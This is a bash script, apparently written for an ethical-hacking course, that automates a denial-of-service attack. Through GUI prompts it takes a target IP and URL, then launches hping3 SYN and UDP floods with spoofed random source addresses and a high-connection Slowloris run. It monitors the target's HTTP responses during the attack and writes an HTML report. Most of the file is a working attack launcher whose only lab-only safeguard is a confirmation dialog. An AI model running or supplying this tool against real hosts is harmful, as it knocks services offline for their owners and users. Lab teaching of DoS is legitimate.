#!/bin/bash
###############################################################################
# DoS Attack Simulation - All-in-One Launcher
# Course: Cybersecurity & Ethical Hacking
#
# Single-file version: GUI prompts (zenity) + orchestration of hping3 and
# slowhttptest against a target you specify, with monitoring and an HTML
# report generated at the end. Run this one file to do everything.
#
# Only ever point this at a machine you own/control (your lab victim VM).
###############################################################################

set -e

# ---------------------------------------------------------------------------
# Dependency check
# ---------------------------------------------------------------------------
MISSING=""
for cmd in zenity hping3 slowhttptest curl; do
    command -v "$cmd" >/dev/null 2>&1 || MISSING="$MISSING $cmd"
done
if [ -n "$MISSING" ]; then
    echo "[!] Missing required tools:$MISSING"
    echo "    Install with: sudo apt install zenity hping3 slowhttptest curl -y"
    exit 1
fi

TERM_EMU=""
for term in x-terminal-emulator qterminal gnome-terminal xfce4-terminal xterm; do
    if command -v "$term" >/dev/null 2>&1; then TERM_EMU="$term"; break; fi
done
if [ -z "$TERM_EMU" ]; then
    echo "[!] No terminal emulator found. Install xterm: sudo apt install xterm -y"
    exit 1
fi

open_terminal() {
    # $1 = window title, $2 = command to run, $3 = xterm geometry (e.g. "100x30+0+0")
    local title="$1" cmd="$2" geom="${3:-100x30+0+0}"
    case "$TERM_EMU" in
        gnome-terminal)
            nohup gnome-terminal --title="$title" -- bash -c "$cmd; exec bash" >/dev/null 2>&1 & disown ;;
        xfce4-terminal)
            nohup xfce4-terminal --title="$title" -e "bash -c \"$cmd; exec bash\"" >/dev/null 2>&1 & disown ;;
        qterminal)
            nohup qterminal -e bash -c "$cmd; exec bash" >/dev/null 2>&1 & disown ;;
        *)
            nohup xterm -T "$title" -geometry "$geom" -e bash -c "$cmd; exec bash" >/dev/null 2>&1 & disown ;;
    esac
    echo "    -> launched '$title' (look for a new window; it may open behind this one)"
}

# ---------------------------------------------------------------------------
# STEP 1: Splash / title screen
# ---------------------------------------------------------------------------
zenity --info \
  --title="DoS Attack Simulation" \
  --width=420 --height=180 \
  --text="<span font='20' weight='bold' foreground='#c0392b'>DoS ATTACK</span>\n\n<span font='11'>Cybersecurity &amp; Ethical Hacking Lab\nSYN Flood + Slowloris Automation</span>" \
  --ok-label="Continue"

# ---------------------------------------------------------------------------
# STEP 2: Ask for victim IP
# ---------------------------------------------------------------------------
VICTIM_IP=$(zenity --entry \
  --title="DoS Attack Simulation" --width=380 \
  --text="Enter the victim machine's IP address:\n(lab-only, e.g. 192.168.56.104)" \
  --entry-text="192.168.56.104")
[ -z "$VICTIM_IP" ] && { zenity --warning --text="No IP entered. Exiting."; exit 1; }
if ! [[ "$VICTIM_IP" =~ ^([0-9]{1,3}\.){3}[0-9]{1,3}$ ]]; then
    zenity --error --text="'$VICTIM_IP' doesn't look like a valid IP address."
    exit 1
fi

# ---------------------------------------------------------------------------
# STEP 3: Ask for duration
# ---------------------------------------------------------------------------
DURATION=$(zenity --entry \
  --title="DoS Attack Simulation" --width=380 \
  --text="Enter test duration in seconds:\n(used for Slowloris + monitoring window)" \
  --entry-text="180")
if [ -z "$DURATION" ] || ! [[ "$DURATION" =~ ^[0-9]+$ ]]; then
    zenity --error --text="Invalid duration. Please enter a number of seconds."
    exit 1
fi

# ---------------------------------------------------------------------------
# STEP 3b: Ask for the target URL (used by Slowloris; defaults to the IP,
#   but editable so you can use a domain name from /etc/hosts, a path, https, etc.)
# ---------------------------------------------------------------------------
TARGET_URL=$(zenity --entry \
  --title="DoS Attack Simulation" --width=420 \
  --text="Enter the target URL for the Slowloris test:" \
  --entry-text="http://${VICTIM_IP}/")
if [ -z "$TARGET_URL" ]; then
    zenity --error --text="No target URL entered. Exiting."
    exit 1
fi
if ! [[ "$TARGET_URL" =~ ^https?:// ]]; then
    zenity --error --text="URL must start with http:// or https://"
    exit 1
fi

# ---------------------------------------------------------------------------
# STEP 4: Confirm
# ---------------------------------------------------------------------------
zenity --question --title="Confirm" --width=380 \
  --text="Target IP:  <b>$VICTIM_IP</b>\nTarget URL: <b>$TARGET_URL</b>\nDuration:   <b>${DURATION}s</b>\n\nOnly proceed if this is your own lab victim machine.\n\nStart the test now?" \
  --ok-label="Start" --cancel-label="Cancel"

# ---------------------------------------------------------------------------
# STEP 4b: Get sudo password ONCE, upfront
#   (avoids the earlier problem where the SYN flood terminal opened behind
#   the Slowloris terminal and silently waited for a password you couldn't see)
# ---------------------------------------------------------------------------
SUDO_PASS=$(zenity --password --title="Sudo Password Required" --width=380 \
  --text="Enter your sudo password.\nIt will be used to launch both attack tools automatically.")
[ -z "$SUDO_PASS" ] && { zenity --error --text="No password entered. Exiting."; exit 1; }

if ! echo "$SUDO_PASS" | sudo -S -k true 2>/dev/null; then
    zenity --error --text="Incorrect sudo password. Please re-run and try again."
    exit 1
fi

# Store password briefly in a memory-backed (tmpfs) file, not on disk, with
# tight permissions; delete it as soon as both terminals have started.
PASS_FILE=$(mktemp /dev/shm/dospass_XXXXXX)
chmod 600 "$PASS_FILE"
printf '%s\n' "$SUDO_PASS" > "$PASS_FILE"
unset SUDO_PASS
trap 'rm -f "$PASS_FILE" 2>/dev/null' EXIT

# ---------------------------------------------------------------------------
# Config derived from answers
# ---------------------------------------------------------------------------
TARGET="$VICTIM_IP"
TEST_DURATION="$DURATION"
MONITOR_INTERVAL=2
SYN_FLOOD_PORT=80
UDP_FLOOD_PORT=53

TIMESTAMP=$(date +%Y%m%d_%H%M%S)
WORKDIR="$HOME/dos_lab_${TIMESTAMP}"
MONITOR_LOG="${WORKDIR}/monitor_log.csv"
REPORT_FILE="${WORKDIR}/report.html"
SLOWLORIS_PREFIX="${WORKDIR}/slowloris_result"
mkdir -p "$WORKDIR"

echo "[*] Working directory: $WORKDIR"
echo "[*] Target: $TARGET   Duration: ${TEST_DURATION}s"

# ---------------------------------------------------------------------------
# STEP 5: Baseline
# ---------------------------------------------------------------------------
echo "timestamp,phase,http_status,response_time_s" > "$MONITOR_LOG"
BASELINE=$(curl -m 5 -w "%{http_code},%{time_total}" -o /dev/null -s "$TARGET_URL" || echo "000,timeout")
echo "$(date +%H:%M:%S),baseline,${BASELINE}" >> "$MONITOR_LOG"
echo "[*] Baseline: $BASELINE"

# ---------------------------------------------------------------------------
# STEP 6: Open target in browser
# ---------------------------------------------------------------------------
command -v firefox >/dev/null 2>&1 && firefox "$TARGET_URL" >/dev/null 2>&1 &

# ---------------------------------------------------------------------------
# STEP 7: Launch SYN flood terminal
# ---------------------------------------------------------------------------
echo "[*] Launching SYN flood terminal..."
open_terminal "SYN Flood - hping3" \
  "echo '[SYN FLOOD] Target: $TARGET  (Ctrl+C to stop)'; sudo -S hping3 -S --flood -V -p $SYN_FLOOD_PORT --rand-source $TARGET < $PASS_FILE" \
  "100x25+0+0"
sleep 3

# ---------------------------------------------------------------------------
# STEP 7b: Launch UDP flood terminal
# ---------------------------------------------------------------------------
echo "[*] Launching UDP flood terminal..."
open_terminal "UDP Flood - hping3" \
  "echo '[UDP FLOOD] Target: $TARGET  Port: $UDP_FLOOD_PORT  (Ctrl+C to stop)'; sudo -S hping3 --udp --flood -V -p $UDP_FLOOD_PORT --rand-source $TARGET < $PASS_FILE" \
  "100x25+0+400"
sleep 3

# ---------------------------------------------------------------------------
# STEP 8: Launch Slowloris terminal
# ---------------------------------------------------------------------------
echo "[*] Launching Slowloris terminal..."
open_terminal "Slowloris - slowhttptest" \
  "echo '[SLOWLORIS] Target: $TARGET_URL  Duration: ${TEST_DURATION}s'; sudo -S slowhttptest -c 65399 -H -g -o $SLOWLORIS_PREFIX -i 10 -r 300 -t GET -u $TARGET_URL -x 24 -l $TEST_DURATION < $PASS_FILE" \
  "100x25+750+0"
sleep 3

# Password no longer needed once all tools have started
rm -f "$PASS_FILE" 2>/dev/null || true

# ---------------------------------------------------------------------------
# STEP 9: "Stop Attacks & Generate Report" button (runs alongside monitoring)
# ---------------------------------------------------------------------------
(
  zenity --info \
    --title="DoS Attack Simulation - Running" \
    --width=380 --height=140 \
    --text="Attacks are running against <b>$TARGET</b>.\n(SYN Flood, UDP Flood, Slowloris)\n\nClick the button below at any time to stop all attacks immediately and generate the report." \
    --ok-label="Stop Attacks & Generate Report" 2>/dev/null
) &
STOP_DIALOG_PID=$!

# ---------------------------------------------------------------------------
# STEP 10: Monitor (exits early if Stop button is clicked, or after TEST_DURATION)
# ---------------------------------------------------------------------------
echo "[*] Monitoring target for up to ${TEST_DURATION}s (or until you click Stop)..."
END_TIME=$((SECONDS + TEST_DURATION))
while [ $SECONDS -lt $END_TIME ]; do
    # If the Stop dialog process has exited, the user clicked the button
    if ! kill -0 "$STOP_DIALOG_PID" 2>/dev/null; then
        echo "[*] Stop button clicked — ending attacks now."
        break
    fi
    RESULT=$(curl -m 5 -w "%{http_code},%{time_total}" -o /dev/null -s "$TARGET_URL" || echo "000,timeout")
    echo "$(date +%H:%M:%S),during_attack,${RESULT}" >> "$MONITOR_LOG"
    echo "    $(date +%H:%M:%S) -> $RESULT"
    sleep "$MONITOR_INTERVAL"
done

# Close the Stop dialog if it's still open (duration expired naturally)
kill "$STOP_DIALOG_PID" 2>/dev/null || true
wait "$STOP_DIALOG_PID" 2>/dev/null || true

# ---------------------------------------------------------------------------
# STEP 11: Kill both attack tools and close their terminal windows
# ---------------------------------------------------------------------------
echo "[*] Stopping SYN flood, UDP flood, and Slowloris..."
sudo pkill -f "hping3.*$TARGET" 2>/dev/null || true
sudo pkill -f "slowhttptest.*$TARGET" 2>/dev/null || true

if command -v wmctrl >/dev/null 2>&1; then
    wmctrl -c "SYN Flood - hping3" 2>/dev/null || true
    wmctrl -c "UDP Flood - hping3" 2>/dev/null || true
    wmctrl -c "Slowloris - slowhttptest" 2>/dev/null || true
fi
sleep 1

# ---------------------------------------------------------------------------
# STEP 12: Recovery check
# ---------------------------------------------------------------------------
echo "[*] Waiting 10s then checking recovery..."
sleep 10
RECOVERY=$(curl -m 5 -w "%{http_code},%{time_total}" -o /dev/null -s "$TARGET_URL" || echo "000,timeout")
echo "$(date +%H:%M:%S),after_attack,${RECOVERY}" >> "$MONITOR_LOG"
echo "[*] Recovery: $RECOVERY"

# ---------------------------------------------------------------------------
# STEP 13: Generate report
# ---------------------------------------------------------------------------
echo "[*] Generating report..."
TOTAL_CHECKS=$(($(wc -l < "$MONITOR_LOG") - 1))
FAILED_CHECKS=$(grep -c ",000," "$MONITOR_LOG" || true)

cat > "$REPORT_FILE" <<EOF
<!DOCTYPE html>
<html><head><title>DoS Simulation Report - $TIMESTAMP</title>
<style>
body{font-family:Arial,sans-serif;margin:40px;background:#f4f4f4;}
h1{color:#c0392b;} table{border-collapse:collapse;width:100%;background:#fff;}
th,td{border:1px solid #ccc;padding:8px;text-align:left;}
th{background:#2c3e50;color:#fff;} .fail{background:#f8d7da;} .ok{background:#d4edda;}
.summary{background:#fff;padding:15px;margin-bottom:20px;border-left:5px solid #c0392b;}
</style></head><body>
<h1>DoS Attack Simulation Report</h1>
<div class="summary">
<p><b>Target:</b> $TARGET</p>
<p><b>Test date:</b> $(date)</p>
<p><b>Attacks used:</b> SYN Flood, UDP Flood (hping3), Slowloris (slowhttptest)</p>
<p><b>Duration monitored:</b> ${TEST_DURATION}s</p>
<p><b>Baseline response:</b> $BASELINE</p>
<p><b>Post-attack recovery:</b> $RECOVERY</p>
<p><b>Total checks during attack:</b> $TOTAL_CHECKS</p>
<p><b>Failed/timed-out checks:</b> $FAILED_CHECKS</p>
</div>
<h2>Detailed Log</h2>
<table><tr><th>Time</th><th>Phase</th><th>HTTP Status</th><th>Response Time (s)</th></tr>
EOF

tail -n +2 "$MONITOR_LOG" | while IFS=',' read -r ts phase status rtime; do
    ROWCLASS="ok"; [ "$status" == "000" ] && ROWCLASS="fail"
    echo "<tr class=\"$ROWCLASS\"><td>$ts</td><td>$phase</td><td>$status</td><td>${rtime}s</td></tr>" >> "$REPORT_FILE"
done

cat >> "$REPORT_FILE" <<EOF
</table>
<p style="margin-top:20px;color:#666;">Full slowhttptest report: <a href="${SLOWLORIS_PREFIX}.html">${SLOWLORIS_PREFIX}.html</a></p>
</body></html>
EOF

echo "[*] Report saved: $REPORT_FILE"
command -v firefox >/dev/null 2>&1 && firefox "$REPORT_FILE" >/dev/null 2>&1 &

zenity --info --width=380 --text="Test complete!\n\nReport saved to:\n$REPORT_FILE" --ok-label="Done" || true

echo "==================================================================="
echo " DONE. Files saved in: $WORKDIR"
echo "==================================================================="
